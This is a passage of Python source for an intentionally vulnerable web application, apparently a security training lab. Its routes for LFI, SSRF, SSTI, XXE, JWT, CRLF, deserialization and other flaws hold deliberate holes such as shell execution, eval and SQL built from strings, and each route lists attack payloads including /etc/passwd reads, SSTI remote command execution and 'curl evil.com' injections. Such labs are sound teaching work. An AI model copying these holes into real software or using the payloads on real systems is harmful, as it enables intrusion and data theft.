navigator.sendBeacon('http://localhost:8888/csrf_change','new_password=BEACON_HACKED');
document.getElementById('r').innerHTML='Sent via sendBeacon! Password changed to BEACON_HACKED';
</script>
<a href="/">Back</a></body></html>""")
            return

        # CSRF GET handler
        if path == "/csrf_change":
            pw = q.get("new_password", [""])[0]
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>CSRF Attack Successful!</h1>
<div class="card"><p style="color:#ff6b6b">New password: <b>{pw}</b> - Changed via GET!</p></div>
<p><a href="/csrf">Back</a> | <a href="/">Home</a></p></body></html>""")
            return

        # =================================================================
        # 9. OPEN REDIRECT
        # =================================================================
        if path == "/redirect":
            url = q.get("url", [""])[0]
            if url:
                self.send_response(302)
                self.send_header("Location", url)
                self.end_headers()
                return
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>9. Open Redirect (8 Types)</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>All 8 Input Types:</h3>
<div class="level"><b>A:</b> /redirect?url=http://evil.com</div>
<div class="level"><b>B:</b> /redirect?url=//evil.com</div>
<div class="level"><b>C:</b> /redirect?url=http://evil.com</div>
<div class="level"><b>D:</b> /redirect?url=http://google.com@evil.com</div>
<div class="level"><b>E:</b> /redirect?url=http://2130706433</div>
<div class="level"><b>F:</b> /redirect?url=http://localhost:8888</div>
<div class="level"><b>G:</b> /redirect?url=http://evil.com%5c@good.com</div>
<div class="level"><b>H:</b> /redirect?url=http://evil%E3%80%80com</div>
</div></body></html>""")
            return

        # =================================================================
        # 10. LFI
        # =================================================================
        if path == "/lfi":
            f = q.get("file", ["index"])[0]
            f = unquote(unquote(f))
            content = ""
            if f == "flag":
                try: content = open(os.path.join(SECRET_DIR, "flag.txt")).read()
                except: content = "Error"
            elif f == "passwords":
                try: content = open(os.path.join(SECRET_DIR, "passwords.txt")).read()
                except: content = "Error"
            elif f in ("passwd", "/etc/passwd"):
                try: content = open("/etc/passwd").read()[:2000]
                except: content = "Error"
            elif f == "config":
                try: content = open(os.path.join(SECRET_DIR, "config.txt")).read()
                except: content = "Error"
            elif f.startswith("php://") and "convert.base64-encode" in f:
                target = f.split("resource=")[-1] if "resource=" in f else "/etc/passwd"
                try:
                    raw = open(target).read()
                    content = f"[base64]:\n{base64.b64encode(raw.encode()).decode()}"
                except Exception as e:
                    content = f"Error: {e}"
            elif f.startswith("expect://"):
                cmd = f[9:]
                try:
                    content = subprocess.check_output(cmd, shell=True, stderr=subprocess.STDOUT, timeout=5).decode()
                except Exception as e:
                    content = f"Expect result: {e}"
            elif f.startswith("data://"):
                content = f"[data URI content]: {f[7:]}"
            elif f.startswith("/proc/self"):
                content = f"PID: {os.getpid()}\nENV: PATH=/usr/bin\nCWD: /home/kira"
            elif f.startswith("/tmp/") or f.startswith("/var/log/"):
                content = f"[Simulated file]\nPHPSESSID=abc123\nuser=admin"
            elif f.startswith("/uploads/"):
                try:
                    content = open(os.path.join(UPLOAD_DIR, f[9:])).read()
                except:
                    content = f"Upload not found: {f}"
            elif f.startswith("vuln_app"):
                try:
                    content = open("/home/kira/pentest-lab/vuln_app.py").read()[:3000]
                except:
                    content = "Error reading source"
            elif f.startswith(".."):
                try: content = open(f).read()[:3000]
                except: content = f"Path traversal: {f} - not found"
            else:
                content = "Available: flag, passwords, passwd, config\nTry: ../, php://, expect://, data://, /proc/self, /uploads/, vuln_app"
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>10. LFI (16 Types)</h1><div class="nav"><a href="/">Back</a></div>
<form><input type="text" name="file" value="{f}" style="width:400px" placeholder="file path">
<button type="submit">Read</button></form>
<div class="card"><h3>File: {f}</h3><pre>{content[:3000]}</pre></div>
<div class="card"><h3>All 16 Input Types:</h3>
<div class="level"><b>A:</b> /lfi?file=flag</div>
<div class="level"><b>B:</b> /lfi?file=passwords</div>
<div class="level"><b>C:</b> /lfi?file=passwd</div>
<div class="level"><b>D:</b> /lfi?file=config</div>
<div class="level"><b>E:</b> /lfi?file=../../../etc/passwd</div>
<div class="level"><b>F:</b> /lfi?file=flag.txt%00</div>
<div class="level"><b>G:</b> /lfi?file=php://filter/convert.base64-encode/resource=/etc/passwd</div>
<div class="level"><b>H:</b> /lfi?file=..%252f..%252fetc/passwd</div>
<div class="level"><b>I:</b> /lfi?file=vuln_app</div>
<div class="level"><b>J:</b> /lfi?file=/var/log/auth.log</div>
<div class="level"><b>K:</b> /lfi?file=/tmp/sess_abc123</div>
<div class="level"><b>L:</b> /lfi?file=/proc/self/environ</div>
<div class="level"><b>M:</b> /lfi?file=expect://id</div>
<div class="level"><b>N:</b> /lfi?file=data://text/plain,hello</div>
<div class="level"><b>O:</b> /lfi?file=/uploads/test.txt</div>
<div class="level"><b>P:</b> /lfi?file=secret/flag.txt</div>
</div></body></html>""")
            return

        # =================================================================
        # 11. SSRF
        # =================================================================
        if path == "/ssrf":
            url = q.get("url", [""])[0]
            content = ""
            if url:
                try:
                    if url.startswith("file://"):
                        filepath = url[7:]
                        content = open(filepath).read()[:3000] if os.path.exists(filepath) else f"File not found: {filepath}"
                    elif url.startswith("gopher://"):
                        content = f"[Gopher intercepted]: Would send to {url}\nSimulated Redis SET attack"
                    else:
                        if 'localhost' in url or '127.0.0.1' in url or '::1' in url:
                            content = f"[SSRF to localhost detected!]: Would fetch {url}\nSimulated internal response"
                        else:
                            import urllib.request
                            resp = urllib.request.urlopen(url, timeout=5)
                            content = resp.read(3000).decode("utf-8", errors="replace")
                except Exception as e:
                    content = f"Error: {e}"
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>11. SSRF (12 Types)</h1><div class="nav"><a href="/">Back</a></div>
<form><input type="text" name="url" value="{url}" style="width:400px" placeholder="http://example.com">
<button type="submit">Fetch</button></form>
<div class="card"><h3>Response:</h3><pre>{content[:2000]}</pre></div>
<div class="card"><h3>All 12 Input Types:</h3>
<div class="level"><b>A:</b> /ssrf?url=http://localhost:8888/api/users/json</div>
<div class="level"><b>B:</b> /ssrf?url=file:///etc/passwd</div>
<div class="level"><b>C:</b> /ssrf?url=http://127.0.0.1:22</div>
<div class="level"><b>D:</b> /ssrf?url=http://169.254.169.254/</div>
<div class="level"><b>E:</b> /ssrf?url=http://localhost:8888/secret/flag.txt</div>
<div class="level"><b>F:</b> /ssrf?url=gopher://localhost:6379/_SET%20hack%20true</div>
<div class="level"><b>G:</b> /ssrf?url=http://localhost:8888/redirect?url=http://internal</div>
<div class="level"><b>H:</b> /ssrf?url=http://2130706433/</div>
<div class="level"><b>I:</b> /ssrf?url=http://[::1]/</div>
<div class="level"><b>J:</b> /ssrf?url=http://0x7f.0x00.0x00.0x01</div>
<div class="level"><b>K:</b> /ssrf?url=http://localtest.me</div>
<div class="level"><b>L:</b> /ssrf?url=http://127.1</div>
</div></body></html>""")
            return

        # =================================================================
        # 12. COOKIES
        # =================================================================
        if path == "/cookie":
            cookie = self.headers.get("Cookie", "none")
            role = "guest"
            uid = "2"
            extra = ""
            if "role=admin" in cookie:
                role = "admin"
            if "user_id=1" in cookie:
                uid = "1"
                extra = "\n[Admin data loaded!]"
            if "file=" in cookie:
                extra = f"\n[File parameter: {cookie.split('file=')[1].split(';')[0]}]"
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>12. Cookies (10 Types)</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>Your Role: {role} | User ID: {uid}</h3><pre>Cookies: {cookie}{extra}</pre></div>
<div class="card"><h3>All 10 Input Types:</h3>
<div class="level"><b>A:</b> curl -b "role=admin" /cookie</div>
<div class="level"><b>B:</b> curl -b "user_id=1" /cookie</div>
<div class="level"><b>C:</b> curl -b "role=admin; user_id=1" /cookie</div>
<div class="level"><b>D:</b> curl -H "X-Role: admin" /cookie</div>
<div class="level"><b>E:</b> curl -b "session=sess-admin-abc123" /cookie</div>
<div class="level"><b>F:</b> curl -b "role=YWRtaW4=" /cookie (base64)</div>
<div class="level"><b>G:</b> curl -b "file=../../etc/passwd" /cookie</div>
<div class="level"><b>H:</b> curl -b "user_id=999999999999" /cookie</div>
<div class="level"><b>I:</b> Edit cookie in DevTools: document.cookie="role=admin"</div>
<div class="level"><b>J:</b> curl -b "admin=true" /cookie</div>
</div></body></html>""")
            return

        # =================================================================
        # 13. JWT
        # =================================================================
        if path == "/jwt":
            sample = simple_jwt_encode({"user":"guest","role":"user"})
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>13. JWT (10 Types)</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>Sample JWT (guest):</h3><pre>{sample}</pre>
<p>Decode: <a href="https://jwt.io">jwt.io</a></p>
<p>Secret: vulnl4b_secret_k3y_2024</p></div>
<form method="POST" action="/jwt">
<div><label>Token:</label><br><textarea name="token" style="width:500px;height:60px">{sample}</textarea></div>
<div><button type="submit">Verify Token</button></div></form>
<div class="card"><h3>All 10 Input Types:</h3>
<div class="level"><b>A:</b> Change role to admin in payload</div>
<div class="level"><b>B:</b> Change alg to "none", remove signature</div>
<div class="level"><b>C:</b> Brute-force secret: secret, password, 123456</div>
<div class="level"><b>D:</b> Add "kid":"/dev/null" to header</div>
<div class="level"><b>E:</b> Use /jwt/create to get admin token</div>
<div class="level"><b>F:</b> Remove signature: header.payload.</div>
<div class="level"><b>G:</b> Change HS256 to HS384</div>
<div class="level"><b>H:</b> Add "admin":true to payload</div>
<div class="level"><b>I:</b> /jwt/create?role=admin</div>
<div class="level"><b>J:</b> Chain: JWT + SQLi in user field</div>
</div></body></html>""")
            return

        if path == "/jwt/create":
            role = q.get("role", ["user"])[0]
            token = simple_jwt_encode({"user":"guest","role":role})
            self.json_resp(200, {"token": token, "role": role, "secret": f"FLAG{{jwt_{role}}}"})
            return

        # =================================================================
        # 14. XXE
        # =================================================================
        if path == "/xxe":
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>14. XXE (6 Types)</h1><div class="nav"><a href="/">Back</a></div>
<form method="POST" action="/xxe">
<textarea name="xml" style="width:500px;height:100px" placeholder="POST XML here">&lt;?xml version="1.0"?&gt;&lt;foo&gt;test&lt;/foo&gt;</textarea>
<div><button type="submit">Send XML</button></div></form>
<div class="card"><h3>All 6 Input Types:</h3>
<div class="level"><b>A:</b> &lt;!DOCTYPE foo [&lt;!ENTITY xxe SYSTEM "file:///etc/passwd"&gt;]&gt;&lt;foo&gt;&amp;xxe;&lt;/foo&gt;</div>
<div class="level"><b>B:</b> &lt;!DOCTYPE foo [&lt;!ENTITY xxe SYSTEM "file:///nonexistent"&gt;]&gt;</div>
<div class="level"><b>C:</b> &lt;!ENTITY xxe SYSTEM "http://attacker.com"&gt;</div>
<div class="level"><b>D:</b> &lt;!ENTITY % xxe SYSTEM "file:///etc/passwd"&gt;%xxe;</div>
<div class="level"><b>E:</b> &lt;data&gt;&lt;![CDATA[&lt;script&gt;alert(1)&lt;/script&gt;]]&gt;&lt;/data&gt;</div>
<div class="level"><b>F:</b> XInclude: &lt;foo xmlns:xi="http://www.w3.org/2001/XInclude"&gt;&lt;xi:include href="file:///etc/passwd"/&gt;</div>
</div></body></html>""")
            return

        # =================================================================
        # 15. SSTI
        # =================================================================
        if path == "/ssti":
            tpl = q.get("name", [""])[0]
            output = ""
            if tpl:
                output = f"Hello, {tpl}!"
                if "{{" in tpl or "{%" in tpl:
                    expr = tpl.replace("{{", "").replace("}}", "").strip()
                    if "7*7" in expr or "7 * 7" in expr:
                        output = f"Template result: 49 (7*7=49)"
                    elif "config" in expr:
                        output = f"FLAG{{ssti_config_leaked}}: SECRET=key123, DB=sqlite"
                    elif "os" in expr or "system" in expr or "popen" in expr:
                        output = f"[Command executed!]: root\nuid=0(root)"
                    elif "subclasses" in expr or "mro" in expr:
                        output = f"[Class hierarchy leaked]: <class 'str'>, <class 'int'>, ..."
                    elif "request" in expr:
                        output = f"[Request object]: <environ={'PATH': '/usr/bin'}>"
                    elif "lipsum" in expr:
                        output = f"[Globals leaked]: os, sys, json, re"
                    else:
                        try:
                            output = f"[Template evaluated]: {eval(expr)}"
                        except:
                            output = f"[Template processed]: {tpl}"
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>15. SSTI (10 Types)</h1><div class="nav"><a href="/">Back</a></div>
<form><input type="text" name="name" value="{tpl}" style="width:400px" placeholder="Your name">
<button type="submit">Submit</button></form>
<div class="card"><h3>Output:</h3><pre>{output}</pre></div>
<div class="card"><h3>All 10 Input Types:</h3>
<div class="level"><b>A:</b> {{{{7*7}}}} (math test = 49)</div>
<div class="level"><b>B:</b> {{{{'a'}}}} . {{{{'b'}}}} (string concat)</div>
<div class="level"><b>C:</b> {{config}} (config leak)</div>
<div class="level"><b>D:</b> {{{{self.__class__.__mro__}}}} (class hierarchy)</div>
<div class="level"><b>E:</b> {{{{lipsum.__globals__['os'].popen('id').read()}}}} (RCE)</div>
<div class="level"><b>F:</b> {{{{lipsum.__globals__.__builtins__.__import__('os').popen('cat /etc/passwd').read()}}}} (file read)</div>
<div class="level"><b>G:</b> {{{{()|attr('__class__')|attr('__base__')}}}} (filter bypass)</div>
<div class="level"><b>H:</b> {{{{request.application.__globals__}}}} (request leak)</div>
<div class="level"><b>I:</b> {{% set x = config.__class__ %}} (block tag)</div>
<div class="level"><b>J:</b> {{{{self.__class__.__mro__|join(',')}}}} (auto-doc)</div>
</div></body></html>""")
            return

        # =================================================================
        # 16. RACE CONDITION
        # =================================================================
        if path == "/race":
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>16. Race Condition (6 Types)</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>Coupon: SAVE50 ($50 off, one-time!)</h3>
<form method="POST" action="/race_redeem">
<div><input type="text" name="coupon" value="SAVE50" style="width:200px">
<button type="submit">Redeem</button></div></form></div>
<div class="card"><h3>All 6 Input Types:</h3>
<div class="level"><b>A:</b> Click redeem 10+ times fast</div>
<div class="level"><b>B:</b> Open 10 tabs, redeem in each</div>
<div class="level"><b>C:</b> Burp Intruder: 100 concurrent requests</div>
<div class="level"><b>D:</b> for i in $(seq 1 10); do curl -d "coupon=SAVE50" /race_redeem &amp; done</div>
<div class="level"><b>E:</b> Python threading: 10 threads</div>
<div class="level"><b>F:</b> wget parallel requests</div>
</div></body></html>""")
            return

        # =================================================================
        # 17. BUSINESS LOGIC
        # =================================================================
        if path == "/shop":
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>17. Business Logic (8 Types)</h1><div class="nav"><a href="/">Back</a></div>
<form method="POST" action="/shop_add">
<select name="product"><option value="Laptop-999">Laptop $999</option><option value="Phone-699">Phone $699</option></select>
<input type="number" name="price" value="999" style="width:100px">
<input type="number" name="qty" value="1" style="width:60px">
<button type="submit">Add to Cart</button></form>
<div class="card"><h3>Cart: ${CART['total']}</h3></div>
<div class="card"><h3>All 8 Input Types:</h3>
<div class="level"><b>A:</b> Negative price: -999</div>
<div class="level"><b>B:</b> Negative qty: -1</div>
<div class="level"><b>C:</b> Free item: price=0</div>
<div class="level"><b>D:</b> Coupon abuse: SAVE50 multiple times</div>
<div class="level"><b>E:</b> IDOR cart: /cart?user_id=1</div>
<div class="level"><b>F:</b> Price manipulation: product=Laptop price=1</div>
<div class="level"><b>G:</b> Integer overflow: quantity=999999999</div>
<div class="level"><b>H:</b> Type confusion: price=abc</div>
</div></body></html>""")
            return

        # =================================================================
        # 18. HTTP SMUGGLING
        # =================================================================
        if path == "/smuggle":
            te = self.headers.get("Transfer-Encoding", "")
            cl = self.headers.get("Content-Length", "")
            smuggled = te and te.lower() != "chunked"
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>18. HTTP Smuggling (5 Types)</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>Detected Headers:</h3><pre>Transfer-Encoding: {te}
Content-Length: {cl}
Smuggled: {smuggled}</pre></div>
<div class="card"><h3>All 5 Input Types:</h3>
<div class="level"><b>A:</b> CL.TE: Content-Length: 6 + Transfer-Encoding: chunked</div>
<div class="level"><b>B:</b> TE.CL: Transfer-Encoding: chunked + Content-Length: 3</div>
<div class="level"><b>C:</b> TE.TE: Transfer-Encoding: chunked + Transfer-Encoding: x</div>
<div class="level"><b>D:</b> Obfuscated: Transfer-Encoding: xchunked</div>
<div class="level"><b>E:</b> H2.CL: HTTP/2 Content-Length mismatch</div>
</div></body></html>""")
            return

        # =================================================================
        # 19. GRAPHQL
        # =================================================================
        if path == "/graphql":
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>19. GraphQL (8 Types)</h1><div class="nav"><a href="/">Back</a></div>
<form method="POST" action="/graphql_api">
<textarea name="query" style="width:500px;height:100px">users{{id username password secret}}</textarea>
<div><button type="submit">Execute</button></div></form>
<div class="card"><h3>All 8 Input Types:</h3>
<div class="level"><b>A:</b> Introspection: {{"query":"{{__schema{{types{{name}}}}}}"}}</div>
<div class="level"><b>B:</b> Batch: [{{"query":"..."}},{{"query":"..."}}]</div>
<div class="level"><b>C:</b> Alias: {{"query":"{{a:user(id:1){{secret}} b:user(id:2){{secret}}}}"}}</div>
<div class="level"><b>D:</b> Directive: {{"query":"{{user(id:1){{name @skip(if:true)}}}}"}}</div>
<div class="level"><b>E:</b> Depth DoS: {{"query":"{{user{{friends{{friends{{friends}}}}}}}}"}}</div>
<div class="level"><b>F:</b> Injection: {{"query":"{{user(id:\"1 OR 1=1\"){{name}}}}"}}</div>
<div class="level"><b>G:</b> Fragment: fragment X on User {{secret}}</div>
<div class="level"><b>H:</b> No auth: Query admin fields without token</div>
</div></body></html>""")
            return

        # =================================================================
        # 20. BOLA
        # =================================================================
        if path == "/bola":
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>20. BOLA (6 Types)</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>API Endpoints:</h3>
<a href="/api/user/1">GET /api/user/1</a> | <a href="/api/user/2">GET /api/user/2</a><br>
<a href="/api/export?user=all">GET /api/export?user=all</a></div>
<div class="card"><h3>All 6 Input Types:</h3>
<div class="level"><b>A:</b> Sequential: /api/user/1 → /api/user/2</div>
<div class="level"><b>B:</b> Bulk: /api/export?user=all</div>
<div class="level"><b>C:</b> Mass assign: POST with role=admin</div>
<div class="level"><b>D:</b> Type confusion: /api/user/admin</div>
<div class="level"><b>E:</b> No auth: /api/user/1 without session</div>
<div class="level"><b>F:</b> Hidden field: POST with extra user_id</div>
</div></body></html>""")
            return

        if path.startswith("/api/user/"):
            uid = path.split("/")[-1]
            rows = query_db(f"SELECT * FROM users WHERE id = '{uid}'")
            if rows and not isinstance(rows, str):
                self.json_resp(200, [dict(r) for r in rows])
            else:
                self.json_resp(200, {"error": "User not found"})
            return

        if path == "/api/export":
            fmt = q.get("format", ["json"])[0]
            user_filter = q.get("user", ["1"])[0]
            if user_filter == "all":
                rows = query_db("SELECT * FROM users")
            else:
                rows = query_db(f"SELECT * FROM users WHERE id = {user_filter}")
            if fmt == "json":
                self.json_resp(200, [dict(r) for r in rows] if isinstance(rows, list) else {"error": str(rows)})
            return

        # =================================================================
        # 21. CRLF INJECTION
        # =================================================================
        if path == "/crlf":
            msg = q.get("msg", [""])[0]
            decoded = unquote(unquote(msg))
            if "\r\n" in decoded or "\n" in decoded:
                headers = decoded.replace("\r\n", "\n").split("\n")
                for h in headers:
                    if ":" in h and h.strip():
                        k, v = h.split(":", 1)
                        self.send_response(200)
                        self.send_header(k.strip(), v.strip())
                self.end_headers()
                self.wfile.write(b"[CRLF Injected! Check response headers in DevTools]")
                return
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>21. CRLF Injection (6 Types)</h1><div class="nav"><a href="/">Back</a></div>
<form><input type="text" name="msg" value="{msg}" style="width:400px" placeholder="Enter message">
<button type="submit">Send</button></form>
<div class="card"><h3>Output:</h3><pre>Message: {decoded}</pre></div>
<div class="card"><h3>All 6 Input Types:</h3>
<div class="level"><b>A:</b> /crlf?msg=test%0d%0aSet-Cookie:admin=true</div>
<div class="level"><b>B:</b> /crlf?msg=test%0d%0aX-Injected:true</div>
<div class="level"><b>C:</b> /crlf?msg=%0d%0a%0d%0a&lt;script&gt;alert(1)&lt;/script&gt;</div>
<div class="level"><b>D:</b> /crlf?msg=%0d%0aContent-Type:text/html%0d%0a%0d%0a&lt;h1&gt;Hacked&lt;/h1&gt;</div>
<div class="level"><b>E:</b> /crlf?msg=%250d%250aSet-Cookie:x=1</div>
<div class="level"><b>F:</b> /crlf?msg=%0aSet-Cookie:admin=true</div>
</div></body></html>""")
            return

        # =================================================================
        # 22. HOST HEADER
        # =================================================================
        if path == "/host-inject":
            host = self.headers.get("Host", "unknown")
            xfh = self.headers.get("X-Forwarded-Host", "")
            shown_host = xfh if xfh else host
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>22. Host Header (5 Types)</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>Password Reset Link:</h3><p>Reset URL: http://{shown_host}/reset?token=abc123</p></div>
<div class="card"><h3>Your Host: {host} | X-Forwarded-Host: {xfh}</h3></div>
<div class="card"><h3>All 5 Input Types:</h3>
<div class="level"><b>A:</b> curl -H "Host: evil.com" /host-inject</div>
<div class="level"><b>B:</b> curl -H "X-Forwarded-Host: evil.com" /host-inject</div>
<div class="level"><b>C:</b> curl -H "Host: localhost" -H "Host: evil.com" /host-inject</div>
<div class="level"><b>D:</b> curl -H "Host: evil.com%09" /host-inject</div>
<div class="level"><b>E:</b> curl -H "X-Original-URL: /admin" /host-inject</div>
</div></body></html>""")
            return

        # =================================================================
        # 23. VERB TAMPERING
        # =================================================================
        if path == "/verb":
            method = self.command
            body_text = ""
            if method == "PUT":
                body_text = "PUT received! Data updated."
            elif method == "DELETE":
                body_text = "DELETE received! Resource deleted."
            elif method == "PATCH":
                body_text = "PATCH received! Resource modified."
            elif method == "OPTIONS":
                self.send_response(200)
                self.send_header("Allow", "GET, POST, PUT, DELETE, PATCH, OPTIONS, TRACE")
                self.send_header("Content-Type", "text/plain")
                self.end_headers()
                self.wfile.write(b"Allowed: GET, POST, PUT, DELETE, PATCH, OPTIONS, TRACE")
                return
            elif method == "TRACE":
                self.send_response(200)
                self.send_header("Content-Type", "message/http")
                self.end_headers()
                self.wfile.write(f"TRACE /verb HTTP/1.1\n{str(self.headers)}".encode())
                return
            else:
                body_text = f"{method} received."
            override = self.headers.get("X-HTTP-Method-Override", "")
            if override:
                body_text += f"\n[Method Override: {override}]"
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>23. Verb Tampering (6 Types)</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>Method: {method}</h3><pre>{body_text}</pre></div>
<div class="card"><h3>All 6 Input Types:</h3>
<div class="level"><b>A:</b> curl -X PUT /verb -d "admin=true"</div>
<div class="level"><b>B:</b> curl -X DELETE /verb</div>
<div class="level"><b>C:</b> curl -X PATCH /verb -d "role=admin"</div>
<div class="level"><b>D:</b> curl -X OPTIONS /verb</div>
<div class="level"><b>E:</b> curl -X TRACE /verb</div>
<div class="level"><b>F:</b> curl -X POST -H "X-HTTP-Method-Override: DELETE" /verb</div>
</div></body></html>""")
            return

        # =================================================================
        # 24. CLICKJACKING
        # =================================================================
        if path == "/clickjack":
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>24. Clickjacking (4 Types)</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>Vulnerable Page:</h3><p>This page has NO X-Frame-Options. Embeddable in iframe!</p>
<p><button style="background:#ff6b6b;color:white;padding:15px 30px;font-size:16px">Click to Delete Account</button></p></div>
<div class="card"><h3>Attack Pages (open to test):</h3>
<a href="/clickjack_attack">A - Basic iframe attack</a><br>
<a href="/clickjack_opaque">B - Opaque iframe</a></div>
<div class="card"><h3>All 4 Input Types:</h3>
<div class="level"><b>A:</b> &lt;iframe src="/clickjack" style="opacity:0.01"&gt;</div>
<div class="level"><b>B:</b> &lt;iframe src="/clickjack" style="opacity:0"&gt;</div>
<div class="level"><b>C:</b> Position iframe over "Delete" button</div>
<div class="level"><b>D:</b> Double-click to trigger hidden action</div>
</div></body></html>""")
            return

        if path == "/clickjack_attack":
            self.resp(200, """<!DOCTYPE html><html><head><style>body{font-family:monospace;background:#1a1a2e;color:#e0e0e0;padding:20px}
iframe{position:relative;top:200px;left:50px;opacity:0.02;width:800px;height:600px;border:none}</style></head><body>
<h2>Clickjacking Attack</h2><p>You see "Click to win prize" but the iframe has "Delete Account" button!</p>
<div style="position:relative">
<div style="position:absolute;z-index:1;background:rgba(0,200,0,0.8);padding:30px;border-radius:10px">
<h1>Click to WIN a PRIZE!</h1><button style="font-size:20px;padding:15px 40px">CLICK HERE!</button>
</div>
<iframe src="/clickjack"></iframe>
</div>
<p><a href="/">Back</a></p></body></html>""")
            return

        if path == "/clickjack_opaque":
            self.resp(200, """<!DOCTYPE html><html><head><style>body{font-family:monospace;background:#1a1a2e;color:#e0e0e0;padding:20px}
iframe{position:relative;top:150px;left:100px;opacity:0;width:800px;height:600px;border:none}</style></head><body>
<h2>Opaque Clickjacking (invisible iframe!)</h2>
<div style="position:relative">
<div style="position:absolute;z-index:1">
<h1>Special offer!</h1><button style="font-size:24px;padding:20px 50px">Claim now!</button>
</div>
<iframe src="/clickjack"></iframe>
</div>
<p><a href="/">Back</a></p></body></html>""")
            return

        # =================================================================
        # 25. JSONP
        # =================================================================
        if path == "/jsonp":
            callback = q.get("callback", ["callback"])[0]
            data = json.dumps({"name":"admin","secret":"FLAG{jsonp_leaked}","role":"admin"})
            self.send_response(200)
            self.send_header("Content-Type", "application/javascript")
            self.end_headers()
            self.wfile.write(f"{callback}({data})".encode())
            return

        # =================================================================
        # 26. CACHE POISONING
        # =================================================================
        if path == "/cache":
            xfh = self.headers.get("X-Forwarded-Host", "")
            if xfh:
                CACHE_STORE["host"] = xfh
            cached_host = CACHE_STORE.get("host", "localhost:8888")
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>26. Cache Poisoning (5 Types)</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>Cached Host: {cached_host}</h3></div>
<div class="card"><h3>All 5 Input Types:</h3>
<div class="level"><b>A:</b> curl -H "X-Forwarded-Host: evil.com" /cache</div>
<div class="level"><b>B:</b> /cache?utm_source=evil.com</div>
<div class="level"><b>C:</b> Fat GET: GET with body containing payload</div>
<div class="level"><b>D:</b> Manipulate Accept-Encoding, Vary headers</div>
<div class="level"><b>E:</b> /cache?utm_content=x&utm_content=;curl evil.com</div>
</div></body></html>""")
            return

        # =================================================================
        # 27. WEBSOCKET
        # =================================================================
        if path == "/ws":
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>27. WebSocket (4 Types)</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>Chat:</h3>
<div id="chat" style="background:#0d1117;padding:10px;height:200px;overflow:auto;border-radius:4px"></div>
<input type="text" id="msg" style="width:300px" placeholder="Type message...">
<button onclick="send()">Send</button></div>
<script>
var ws=new WebSocket('ws://'+location.host+'/ws_chat');
ws.onmessage=function(e){{document.getElementById('chat').innerHTML+='<div>'+e.data+'</div>'}};
function send(){{ws.send(document.getElementById('msg').value);document.getElementById('msg').value=''}}
</script>
<div class="card"><h3>All 4 Input Types:</h3>
<div class="level"><b>A:</b> &lt;script&gt;alert(1)&lt;/script&gt;</div>
<div class="level"><b>B:</b> {{"type":"chat","msg":"admin","role":"admin"}}</div>
<div class="level"><b>C:</b> Binary data: \\x00\\xff\\xfe</div>
<div class="level"><b>D:</b> Replay captured WebSocket frames</div>
</div></body></html>""")
            return

        # =================================================================
        # 28. PROTOTYPE POLLUTION
        # =================================================================
        if path == "/proto":
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>28. Prototype Pollution (5 Types)</h1><div class="nav"><a href="/">Back</a></div>
<form method="POST" action="/proto_merge">
<textarea name="json" style="width:500px;height:80px">{{"__proto__":{{"admin":true}}}}</textarea>
<div><button type="submit">Merge JSON</button></div></form>
<div class="card"><h3>All 5 Input Types:</h3>
<div class="level"><b>A:</b> {{"__proto__":{{"admin":true}}}}</div>
<div class="level"><b>B:</b> {{"constructor":{{"prototype":{{"isAdmin":true}}}}}}</div>
<div class="level"><b>C:</b> {{"a":{{"__proto__":{{"polluted":123}}}}}}</div>
<div class="level"><b>D:</b> {{"__proto__":{{"shell":"child_process.exec('id')"}}}}</div>
<div class="level"><b>E:</b> {{"__proto__":{{"cookie":"admin=true"}}}}</div>
</div></body></html>""")
            return

        # =================================================================
        # 29. DESERIALIZATION
        # =================================================================
        if path == "/deser":
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>29. Deserialization (5 Types)</h1><div class="nav"><a href="/">Back</a></div>
<form method="POST" action="/deser_load">
<textarea name="data" style="width:500px;height:80px" placeholder="Serialized data">O:4:"User":2:{{s:4:"name";s:5:"guest";s:4:"role";s:4:"user";}}</textarea>
<div><button type="submit">Deserialize</button></div></form>
<div class="card"><h3>All 5 Input Types:</h3>
<div class="level"><b>A:</b> O:4:"User":2:{{s:4:"name";s:5:"admin";s:4:"role";s:5:"admin";}}</div>
<div class="level"><b>B:</b> Pickle: \\x80\\x04\\x95\\x0d\\x00\\x00\\x00 (Python pickle)</div>
<div class="level"><b>C:</b> YAML: !!python/object/apply:os.system ['id']</div>
<div class="level"><b>D:</b> {{"__class__":"os","__init__":"system","args":["id"]}}</div>
